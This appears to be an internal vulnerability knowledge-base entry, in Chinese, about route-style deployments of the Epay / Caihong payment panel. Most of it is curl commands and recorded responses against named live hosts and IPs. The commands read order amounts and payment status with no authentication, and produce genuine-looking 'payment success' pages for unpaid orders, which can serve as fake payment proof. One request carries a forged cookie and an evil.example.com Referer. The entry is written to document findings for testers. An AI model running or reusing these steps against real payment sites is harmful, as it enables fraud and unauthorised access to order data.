# Epay 路由式部署（无 .php 后缀）下的 /gold 金额读取 + 命中分支不校验 status + /paypage/success 支付状态 oracle

## 一句话

Epay / 彩虹易支付系 PHP 支付面板存在**两种可共存的部署形态**：`.php` 直连形态（KB 28127/28152/28229/27992 记录的形态）与 **ThinkPHP 路由式部署**（本文）。
在路由式实例上，根级 `*.php` 一律落统一自定义兜底页（实测 404 / 2020B / `title=「404 - 页面不存在」`），或落 vhost 定制的 404，
**照 KB 里的 `.php` 入口打会得到全阴性假结论**。改用无后缀路由后，同根因缺陷完整成立：

- `GET /gold?out_trade_no=<trade_no>` —— 三档可分，命中档零凭据回吐该订单**应付金额**与 `pay/return/<trade_no>/` 跳转地址；
  且命中分支**不校验订单 status**，`status=0` 的未付单同样被渲染成「支付成功！请点击按钮返回商家页面」（与同实例 `/user/testpay/success` 的「订单未完成支付」自相矛盾）。
- `GET /paypage/success?trade_no=<trade_no>` —— 两档可分，回吐「订单号不存在」/「订单未完成支付」，构成**支付状态 oracle**。

两者均零 Cookie、零 Authorization、零签名、零 Referer、零会话。

## 已实测实例（同一 code 合并）

| 实例 | 源站 | 形态 | /gold 空参 / 不存在 / 命中 | .php 形式 |
|---|---|---|---|---|
| fe.i6ls.com（task#217 finding 3112；task#216 finding 3144 复核） | 81.71.88.37 / 43.169.x（EdgeOne 前置） | 路由式 | 200/2903B md5 `9e5fd727a88ea7e76b4613050340fa18` / 200/2937B md5 `c36b6de7b58c068b09d665553df0b662` / 200/3003~3005B | 全 404（vhost 定制 404 / 2020B 兜底） |
| pay.clygen.com（task#218 finding 3138） | 209.236.112.246 | 路由式 | 200/3009B（命中，含 ¥0.01） | 全 404/2020B，md5 `8fe1101234f9a14f39707e58becc61fd` |
| pay.dtyuedan.cn（task#216 finding 3806） | **81.71.88.37**（与 fe.i6ls.com 同源站 IP 的不同 vhost；公网 DNS A 记录 156.253.107.41 的 443 不可达，rc=7） | 路由式 | 未打空参档 / 200/2937B md5 `09ec34d80e65bd6ea2083604be12209a`「订单号不存在」/ 200/3011B md5 `29cec50e3fbddc3e4a40cecdd7926199`「¥0.01 + 支付成功」 | 未打（该实例 /gold 后缀即落兜底） |

fe.i6ls.com 命中档体积与金额字符串长度线性相关：`¥0.00` / `¥1.00`（4 字符）→ **3003B**；`¥179.00`（6 字符）→ **3005B**，差 2B 恰等于金额字符数差；pay.dtyuedan.cn 的 `¥0.01` 为 3011B（模板/实例差异）。
⇒ 同一模板下**跨单比较体积无意义**，判定必须靠文案（是否出现 `¥金额` + `jumpOutUrl`；是否出现「订单号不存在」）。

两实例的 2020B 兜底页 md5 相同（`8fe1101234f9a14f39707e58becc61fd`），可作同族部署的快速指纹。

同一源站 IP 常挂多个 vhost（81.71.88.37 上同时有 fe.i6ls.com 与 pay.dtyuedan.cn），
一个域名的入口/兜底页签名可平移到同一 IP 的其它域名上，反之亦然。

## 前置条件

1. 目标为 Epay / 彩虹易支付（maajiko-Epay 系）PHP 支付面板，且为 **ThinkPHP 路由式部署**（无后缀路由可达）。
2. 零账号 / 零 Cookie / 零 Authorization / 零 Referer。
3. **必须直连**：`curl -sS -k --noproxy '*'`。走代理/mitm 会 TLS EOF 或改写响应体 → 三档全一样。解析异常时用 `--resolve <host>:443:<origin_ip>` 钉源站。
4. **DNS 坏 A 记录是本族常见陷阱**：pay.dtyuedan.cn 公网 DNS 现解析 `156.253.107.41`，443 完全不可达（curl rc=7），
   而资产登记的源站 `81.71.88.37` 正常。**不做 `--resolve` 会直接判定「站点已下线/不存在」**，是典型的假阴性来源。
5. 桌面浏览器 UA，串行间隔 ≥2s（建议 ≥3s），只做点值抽样。
6. 需要至少一个平台库内已知的 `trade_no`（自控测试单即可）。

## Step 0（最重要）：先判形态，再谈 oracle

本族站点对未部署路径常返回 **200 或 404 + 统一兜底页**，因此状态码不可信，必须先用**随机路径**标定兜底页的字节数与标题。

```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k -m 20 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n')

# 0.1 随机路径基线（记住体积 + 标题 + md5）
curl "${C[@]}" "$H/zzz_nonexistent_$(date +%s)" -o base.body; head -c 300 base.body
#     实测本族实例：404 / 2020B / <title>404 - 页面不存在</title> / md5 8fe1101234f9a14f39707e58becc61fd

# 0.2 形态判定：同一业务路由的 .php 形式 vs 无后缀形式，各打一发
curl "${C[@]}" "$H/gold.php" -o /dev/null      # 实测：404 / 2020B（或 vhost 定制 404）＝ 未部署/被路由模式接管
curl "${C[@]}" "$H/gold"      -o /dev/null     # 实测：200 / 2903~3009B ＝ 非兜底页 → 路由式部署成立
```

实测兜底页族（全部与随机路径逐字节相同）：

```
/zzz_nonexistent_<ts>                        404 / 2020B
/paypage/zzz91407.php                        404 / 2020B
/cashier.php?trade_no=…                      404 / 2020B
/gold.php                                    404 / 2020B（fe.i6ls.com 另见 vhost 定制 404）
/gold.php?out_trade_no=…                     404 / 2020B
/getshop.php                                 404 / 2020B
/paypage/success.php?trade_no=<同单>          404 / 2020B   ← .php 形态未部署
/paypage/wxtrans.php / /paypage/wxtrans      404 / 2020B   （无 5B「No id」分支 ⇒ transfer/settle 读面未部署）
/paypage/red.php?biz_no=probe91407           404 / 2020B
```

⇒ 在这一形态下，KB 28127（gold.php）、28152（cashier.php）、27992（wxtrans.php）、28229（paypage/success.php）的入口**全部不适用**，不要据其阴性结论排除本条。

### Step 0.3：两套「未命中」语义必须分开

同一站点上存在两层兜底，混用会得出相反结论：

| 响应 | 体积/md5 | 语义 |
|---|---|---|
| nginx/静态层兜底 | 404 / 2020B / `8fe1101234f9a14f39707e58becc61fd` / `title=404 - 页面不存在` | 路径整体未映射到应用（`.php` 形态、随机路径） |
| ThinkPHP 路由层「模块未注册」 | 200 / 35B / `797f3bcde02d20679df645d6efdbf4e2` / `{"code":404,"msg":"page not found"}` | 进了应用路由层，但该模块确实不存在 |

实测：`GET /getshop`（无后缀，带 `X-Requested-With: XMLHttpRequest` + 同域 Referer）→ 200/35B「page not found」；
而 `.php` 族一律 2020B。两套语义都要先标定，才谈得上判阴性/阳性。

## Step 0b（强烈建议）：证明「真查库」而不是静态模板

只看到页面上有金额并不够——某些实例模板会写死示例金额。用**「init 默认值 ≠ 提交值 ≠ 回吐值」**三值对照即可一击证明：

```bash
# ① 匿名 init：记下服务端默认 money（实测 pay.clygen.com 为 1）与 csrf/trade_no
curl "${C[@]}" "$H/user/testpay/init" \
  -H "Referer: $H/user/testpay" -H 'X-Requested-With: XMLHttpRequest'
#   实测：200/272B {"code":200,"msg":"ok","data":{"csrf_token":"d030c11e…","trade_no":"20261113011440600","money":1,…}}

# ② 提交一个与默认值不同的金额，拿到真实新单号
curl "${C[@]}" -X POST "$H/user/testpay/submit" \
  -H "Referer: $H/user/testpay" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'money=0.01&typeid=1&csrf_token=<TOKEN>&trade_no=<INIT_TRADE_NO>'
#   实测：200/96B {"code":200,"msg":"ok","data":{"url":"/payment/submit?typeid=1&trade_no=2026111301144388456"}}

# ③ 零 Cookie 读回：金额应等于 0.01（提交值），而不是 1（init 默认值）
curl "${C[@]}" "$H/gold?out_trade_no=2026111301144388456"
#   实测：200/3009B <title>支付结果页面</title> … ¥0.01 … (md5 bbcf6e8eb8e09b539a22b3b35d0304d7)
```

判据：回吐值 = 本人提交值且 ≠ 服务端默认值 ⇒ **服务端按 out_trade_no 查订单表后渲染**，静态模板/固定文案被排除。
若目标未开测试支付（init 非 200），则退化为「用已知真实单号 + 与不存在单号对比文案」，判据强度下降但 oracle 仍成立。
pay.dtyuedan.cn 实例的 init 强依赖**同域 Referer**（见 KB 29327），跨域 Referer 或无 Referer 会被拦。

## Step 1：/gold 三档 —— 零鉴权跨订单金额读取

```bash
# ① 空参：确认端点进入脚本本体
curl "${C[@]}" "$H/gold"
#   实测 fe.i6ls.com：200 / 2903B / md5 9e5fd727a88ea7e76b4613050340fa18
#                    <title>支付结果页面</title> / 「订单号不能为空」

# ② 不存在单号：进回显分支
curl "${C[@]}" "$H/gold?out_trade_no=2099123123595999999"
#   实测 fe.i6ls.com：200 / 2937B / md5 c36b6de7b58c068b09d665553df0b662
#   实测 pay.dtyuedan.cn：200 / 2937B / md5 09ec34d80e65bd6ea2083604be12209a
#                    「订单号不存在」+ 原样回显所提交单号（旁证裸拼接）

# ③ 命中单号：核心证据
curl "${C[@]}" "$H/gold?out_trade_no=<TRADE_NO>" -o gold.body
grep -oE '¥[0-9]+\.[0-9]{2}' gold.body | head -1
grep -oE "jumpOutUrl:'[^']+'" gold.body
#   实测 fe.i6ls.com：200 / 3003B（¥0.00 md5 9cef8db2a191ef89e8b92f4c7c3311a4；¥1.00 md5 7529f040da92760fb8c9090fea4cd326）
#                    历史自控单 ¥179.00 → 200 / 3005B
#   实测 pay.clygen.com：200 / 3009B / ¥0.01（与本人提交值一致）
#   实测 pay.dtyuedan.cn：200 / 3011B / md5 29cec50e3fbddc3e4a40cecdd7926199 / ¥0.01
#   页面 JS：mchData = {action:'jumpOut', jumpOutUrl:'https://<pay-host>/pay/return/<TRADE_NO>/', displayStyle:…} / postData
```

三档状态码同为 200，**只能靠文案与体积区分**；命中档证明服务端按 `out_trade_no` 真实查库渲染，不是固定文案。
命中档体积随金额字符数变化（¥0.00/¥1.00 → 3003B，¥179.00 → 3005B，差 2B = 金额字符数差），跨单比体积无意义。

**命中态字段边界**：`sitename / pid / mch_id / buyer / email / phone / create_time` grep 全 0 命中；命中态可见文本只有 `¥金额`、支付状态文案、`jumpOutUrl`
⇒ 泄露面为「订单存在性 + 应付金额 + 支付状态 + 跳转单号」，**不含商户号与买家 PII**。

## Step 2：/paypage/success 两档 —— 支付状态 oracle

```bash
# 目录存在性 + PHP 执行（下发 PHPSESSID，回 weui 模板）
curl "${C[@]}" "$H/paypage/"
#   实测：200 / 1319B / <h2 class="weui-msg__title">参数不完整</h2> / set-cookie: PHPSESSID=…

# 正向命中：真实单号，status != 1
curl "${C[@]}" "$H/paypage/success?trade_no=<TRADE_NO>" -o s_real.txt
#   实测：200 / 1325B / md5 e79ef9d5bbfa67985d96c1e3dbbfabf6 / 「订单未完成支付」

# 阴性对照：同长度 19 位不存在单号
curl "${C[@]}" "$H/paypage/success?trade_no=2099123123595999999" -o s_none.txt
#   实测：200 / 1322B / md5 aa1c0b389e91f158756445b248d14785 / 「订单号不存在」
```

**真假分叉（关键）**：剥掉 32 位会话串后逐行 diff，唯一差异是 h2 文案，HTML 骨架逐字节一致
⇒ 由 `pre_order` 表 DB 真值驱动的状态机顺序分支，不是统一拦截、不是 CDN 伪造 200。

```
17c17
<         <h2 class="weui-msg__title">订单未完成支付</h2>
---
>         <h2 class="weui-msg__title">订单号不存在</h2>
```

## Step 3：身份无关性决定性对照（换目标必做，唯一变量是身份头）

```bash
# 裸请求 → gold.body；再追加异域 Referer + 伪造 Cookie 打同一条命中请求
curl "${C[@]}" -H 'Referer: https://evil.example.com/x' \
  -H 'Cookie: PHPSESSID=deadbeefdeadbeefdeadbeef00; uid=999999' \
  "$H/gold?out_trade_no=<TRADE_NO>" -o withhdr.body
cmp gold.body withhdr.body && echo CMP_RESULT=IDENTICAL
```

实测 fe.i6ls.com（task#216 / finding 3144）：`200 / 3003B / md5 9cef8db2a191ef89e8b92f4c7c3311a4`，与裸请求 md5 完全一致，`cmp` 输出 **IDENTICAL**
⇒ 零 Cookie、零同域 Referer、零签名 与 带伪造/异域身份头 返回逐字节同一响应，**读取完全不绑会话/商户身份，服务端无任何归属校验**。
这是把「零鉴权」从「我没带 Cookie 也能读」升级为「带别人的/伪造的身份也一样」的决定性证据。

## Step 3b：稳定性与边缘复核

```bash
# ① 同单重复（--resolve 直连源站）
curl "${C[@]}" --resolve <host>:443:<origin_ip> "$H/paypage/success?trade_no=<TRADE_NO>"
#   实测：200/1325B/md5 与首发完全相同 e79ef9d5…，剥会话后 IDENTICAL

# ② 经 CDN 边缘（不加 --resolve）
curl "${C[@]}" "$H/paypage/success?trade_no=<TRADE_NO>"
#   实测：200/1325B/同 md5 e79ef9d5…，无 EO-* 差异头 ⇒ 源站与边缘同源同值

# ③ 三次请求的 PHPSESSID 全不同 ⇒ 零会话依赖
```

## Step 3c（本条核心危害面）：命中分支不校验 status —— 假「支付成功」页

`/gold` 命中后只取 `trade_no` 与 `money` 直接渲染，**全文件没有 `$order['status']` 判定**。
因此 `status=0` 的待支付单与已支付单在页面上无法区分：任何拿到「订单号不存在」否定档的人，
只要手里有一个**未付款**单号，就能得到一张带真实域名、真实金额、真实 `trade_no` 的「支付成功」页。

```bash
# ① 用一张确认未付款的订单（零账号自建或已有）
# ② /gold 读它 → 期望「¥金额 + 支付成功！请点击按钮返回商家页面」
curl "${C[@]}" "$H/gold?out_trade_no=<未付单号>" -o hit.html
grep -oE '¥[0-9]+\.[0-9]{2}|支付成功[^<]*|jumpOutUrl:[^,]*' hit.html

# ③ 决定性反证：同单在业务接口的真实状态（缺这步会把「该单其实付过款」当前提）
curl "${C[@]}" "$H/user/testpay/success?trade_no=<同一未付单号>"
#   实测 pay.clygen.com：200 / 42B / {"code":400,"msg":"订单未完成支付"}
#   实测 pay.dtyuedan.cn：同批 {"code":400,"msg":"订单未完成支付"}
#   实测 ai-airdrop 系 .php 形态：GET /getshop.php?trade_no=<同单> → 200/38B {"code":-1,"msg":"未付款"}
```

实测 pay.dtyuedan.cn（task#216 / finding 3806）两发只读 GET，唯一变量是 `out_trade_no`：

| 请求 | 响应 |
|---|---|
| `GET /gold?out_trade_no=2999111300000000001` | 200 / 2937B / md5 `09ec34d80e65bd6ea2083604be12209a` / `<div class="text">错误提示</div><p>订单号不存在<br/>out_trade_no=2999111300000000001</p>` |
| `GET /gold?out_trade_no=2026111317105859799`（自建未付单） | 200 / 3011B / md5 `29cec50e3fbddc3e4a40cecdd7926199` / `<div class="text">¥0.01</div>` + `<p>支付成功！请点击按钮返回商家页面</p>` + `mchData={action:'jumpOut',jumpOutUrl:'https://pay.dtyuedan.cn/pay/return/2026111317105859799/'};` |

体积 / md5 / 文案 / 图标颜色（红叉 vs 绿勾）全部不同 ⇒ 排除统一兜底页；而同批 `/user/testpay/success` 对该单回「订单未完成支付」
⇒ 页面宣称的「支付成功」与服务端记录直接对立，是**遗漏**而非设计。

源码判据（maajiko/Epay `gold.php` L10-28 + 模板 L72/L74，见 KB 28429）：
```php
$order = $DB->getRow("SELECT * FROM pre_order WHERE trade_no=:trade_no limit 1", ...);
if(!$order) $order = ... api_trade_no ...;
if(!$order) $order = ... bill_mch_trade_no ...;
if($order){ $trade_no=$order['trade_no']; $jump_url=$siteurl.'pay/return/'.$trade_no.'/'; }
else { $errmsg = '订单号不存在<br/>out_trade_no='.$out_trade_no; }
// 全程没有 $order['status'] 判断
```
模板：`¥<?php echo $order['money']?>`、写死「支付成功！请点击按钮返回商家页面」。
对照：同库 `user/test.php` L6 `if($row['status']!=1)sysmsg('订单未完成支付');` —— 两处校验、唯独 gold 不校验。

⇒ `/gold` 的「支付成功」是**静态模板文案**，不构成入账证据；但**足以对外出示「已付款」截图**。
危害定性应同时写清这两面：读面（订单存在性 + 金额 + 状态 oracle）+ 业务面（零成本伪造支付成功页）。

## Step 4：目录级旁证 —— 不是单文件漏配

```bash
curl "${C[@]}" "$H/paypage/?ucode=zzz_none_$(date +%s)"   # 实测 200 / 1316B / 「参数错误」
curl "${C[@]}" "$H/submit.php"                           # 实测 200 / 1842B / 「你还未配置支付接口商户！」
curl "${C[@]}" "$H/"                                     # 实测 200 / 13975B / 正常首页（与兜底页可分）
```

⇒ `paypage/` 目录整体漏加鉴权；且该实例支付通道配置尚未完成（`submit.php` 自陈未配置商户）。

## 判据汇总

| 请求 | 实测状态码/体积 | 文案 | 结论 |
|---|---|---|---|
| `/zzz_nonexistent_<ts>` | 404 / 2020B | 404 - 页面不存在 | **兜底页基线**（形态判定的锚点） |
| `/paypage/zzz91407.php` | 404 / 2020B | 同上 | 应用层软 404 基线 |
| `/gold.php`（各种变体） | 404 / 2020B（或 vhost 定制 404） | 同上 | 路由式部署，`.php` 入口不可用 |
| `/paypage/success.php?trade_no=…` | 404 / 2020B | 同上 | `.php` 形态未部署 |
| `/getshop`（无后缀 + XHR/Referer） | 200 / 35B | `{"code":404,"msg":"page not found"}` | 路由层「模块未注册」，与 2020B 不同义 |
| `/paypage/wxtrans(.php)`、`/paypage/red.php` | 404 / 2020B | 同上 | 相关变体面不存在 |
| `/gold` | 200 / 2903B / md5 9e5fd727… | 订单号不能为空 | 端点存活，进入脚本本体 |
| `/gold?out_trade_no=<不存在>` | 200 / 2937B（fe.i6ls `c36b6de7…`；dtyuedan `09ec34d8…`） | 订单号不存在 + 原样回显 | 否定档 |
| `/gold?out_trade_no=<存在，status=0>` | 200 / 3003~3011B | `¥金额` + `jumpOutUrl` + **「支付成功」** | **肯定档 + 金额读取 + status 盲渲染** |
| 命中请求 + 异域 Referer + 伪造 Cookie | 200，同 md5，cmp IDENTICAL | 同上 | 无归属校验，读取不绑身份 |
| `/user/testpay/init` | 200 / 272B | `data.money` 默认值 | 对照基准（证明非静态模板） |
| `/paypage/` | 200 / 1319B | 参数不完整 | 目录漏鉴权旁证 + 下发 PHPSESSID |
| `/paypage/success?trade_no=<存在>` | 200 / 1325B / md5 e79ef9d5… | 订单未完成支付 | **命中 + `status != 1`** |
| `/paypage/success?trade_no=<不存在>` | 200 / 1322B / md5 aa1c0b38… | 订单号不存在 | 未命中 |
| `/user/testpay/success?trade_no=<未付单>` | 200 / 42B | `{"code":400,"msg":"订单未完成支付"}` | **反证：/gold 的「支付成功」是静态文案** |

体积随实例/模板/金额位数浮动，**判据以文案为准，体积只作趋势参考**；三档（或两档）必须都打，缺一则无法排除固定错误页。

## 与既有条目的关系（勿当重复）

- **KB 28127**（`gold.php` 三档 + 金额 + 异域 Referer/伪造 Cookie 逐字节同一的身份无关性对照）：同一产品的 `.php` 直连形态。**本条补的是路由式部署形态**。
- **KB 28229**（`paypage/success.php` 三态 + 源码级分支判据）：同根因、同文案体系，但那是 `.php` 形态且给出了第三档「订单校验失败」。
- **KB 27992**（wxtrans.php）、**KB 28152**（cashier.php）：本实例全部落 2020B，入口不适用。
- **KB 28429**（gold 命中分支不校验 status → 假「支付成功」页，`.php` 形态 + 源码判据）：本条的 Step 3c 是同一缺陷在路由式实例上的复现；两者互为形态补充，源码判据/危害边界以 28429 为主。
- **KB 28614**（i6ls-clygen 双层兜底判活：35B vs 2020B）：判活判据的展开版，形态判定时配合使用。
- **KB 29327**（pay.dtyuedan.cn 的 SPA + testpay 实例差异）：同一目标的 `/user/testpay` 建单与 Referer 门细节，取单号时配合使用。
- 复用顺序：先按本条 Step 0 判形态 → 路由式打无后缀，`.php` 式打带后缀 → 再套 28127/28229/28429 的危害模型与字段边界。

## 单号来源与可枚举性（如实）

- pay.clygen.com 自控单 `2026111301144388456` 由匿名 `init → submit` 产生，金额可控（本例 0.01），是证明查库的最佳输入。
- pay.dtyuedan.cn 自控单 `2026111317105859799` 由 `/user/testpay` 匿名 `init → submit` 产生（0.01），`/gold` 回吐同额，`/user/testpay/success` 回「未完成支付」。
- fe.i6ls.com 自控单形如 `yyyyMMddHHmmss` + **5 位随机段**。**task#216 实测（finding 3144）**：对 `2026111222274683989` 的邻号 `…990 / …998 / …980` 三发点值抽样，全部落「订单号不存在」（2937B）⇒ 该 5 位段是随机段，**不是顺序序列，不能按时间窗推算**。
- 结论：**随机段长度与随机性依实例而异，先做 2–3 个邻号点值抽样再判断，禁止区间扫描**（红线：≤3 发点值抽样）。
- `/pay/qrcode/<trade_no>/`、`/pay/return/<trade_no>/` 面同命名空间可两态分，可串联做存在性预筛；后者本身就把 trade_no 暴露在 URL 路径段（可作单号来源）。

## 危害判定

- **结构判定 high**：查询侧无任何 uid/商户/会话/归属条件，身份无关性逐字节同一（Step 3）⇒ 任意单号可匿名判定存在性、读应付金额、判支付状态，构成对账/筛单能力。
- **业务面叠加**：命中分支不校验 status（Step 3c）⇒ 任一张未付款单都能生成带真实域名/金额/单号的「支付成功」页，可直接对外出示作为已付款凭证。这一面独立于「能不能读到别人的单」。
- **能力边界（决定实际影响）**：单号随机段不可枚举（邻号抽样全否定）、无批量接口、命中态不含商户号/买家 PII/密钥、只读不写（不改订单状态、不触发回调/退款）⇒ 无法拖库，无法真正入账，实际影响为单笔读取 + 单笔假凭证。
- 报告时按结构缺陷定 high 或按能力边界定 medium 均可，但**必须同时写清能力边界**，不要宣称批量订单遍历或入账。

## 未闭环（如实）

- fe.i6ls.com 实例未持有已支付单号，未取得第三档「订单校验失败」（`status==1`），只主张两态。
- task#216 实例命中的单均为本任务自建（零元出票产物 ¥0.00、自建单 ¥1.00、dtyuedan 的 ¥0.01），**未取得他人单命中样本**，未做区间枚举；跨商户读取在同产品线的 .php 形态（KB 28127，¥74.88）已实证。
- pay.clygen.com 实例未支付自控单，只证明读取面；未枚举真实单号、未批量验证、未支付/退款/改状态。
- pay.dtyuedan.cn 实例的 /gold 未打空参档（只打否定档 + 命中档），形态判定靠 .php 落兜底 + 命中档非兜底页成立。
- 各实例均未取得商户号/买家 PII。

## 常见失败原因（先排除再下结论）

1. **打的是 `.php` 形式** → 落 2020B 兜底页或 vhost 定制 404，误判「系统不存在该功能」。先跑 Step 0 形态判定。
2. **只打了空参一档** → 把真实业务页当成固定文案页，无法证明查库。三档/两档必须都打。
3. **走代理/mitm** → TLS EOF 或响应被改写，全阴性。`--noproxy '*'` 直连。
4. **DNS 是坏 A 记录** → pay.dtyuedan.cn 的公网 A 记录 `156.253.107.41` 443 无响应（rc=7），不 `--resolve` 到源站 `81.71.88.37` 会直接误判「站点已下线」。**先 `curl -v --noproxy '*'` 看是 DNS/TCP 层失败还是应用层失败**，别把连接失败当阴性结论。
5. **相信状态码** → 本族未部署路径可能 200 也可能 404，一律以「体积 + 标题 + 文案」三重判据。
6. **手里的单号不属于该库** → 全落「订单号不存在」。
7. **拿 2020B 当作「订单号不存在」** → 那是 nginx 兜底页；路由层的「不存在」是 35B `page not found`，真正业务否定档是「订单号不存在」+ 原样回显。
8. **按体积判命中** → 命中档体积随金额字符数浮动（3003 vs 3005B，dtyuedan 3011B），跨单比体积会误判；以 `¥金额` + `jumpOutUrl` 文案为准。
9. **只看到「支付成功」没有金额** → 某些实例模板不同，oracle 仍成立，金额读取降级为「未必」。
10. **把页面「支付成功」当入账** → 静态模板文案，必须用同单在业务接口（如 `/user/testpay/success`、`.php` 形态的 `/getshop.php`）复核为「未完成支付/未付款」。
11. **模板已修复**（金额脱敏/错误文案泛化）→ 回显消失但分支仍可能可分，需重新标定体积与文案。

## 流量说明

全部 `curl --noproxy '*'` 直连，未进入平台流量录制，无 traffic_id；
task#216 复核轮 `traffic_search(fe.i6ls.com, contains=gold / out_trade_no)` 亦无匹配。
上述命令与响应（HTTP 码 + 体积 + md5 + 文案 + 金额）可逐条重放。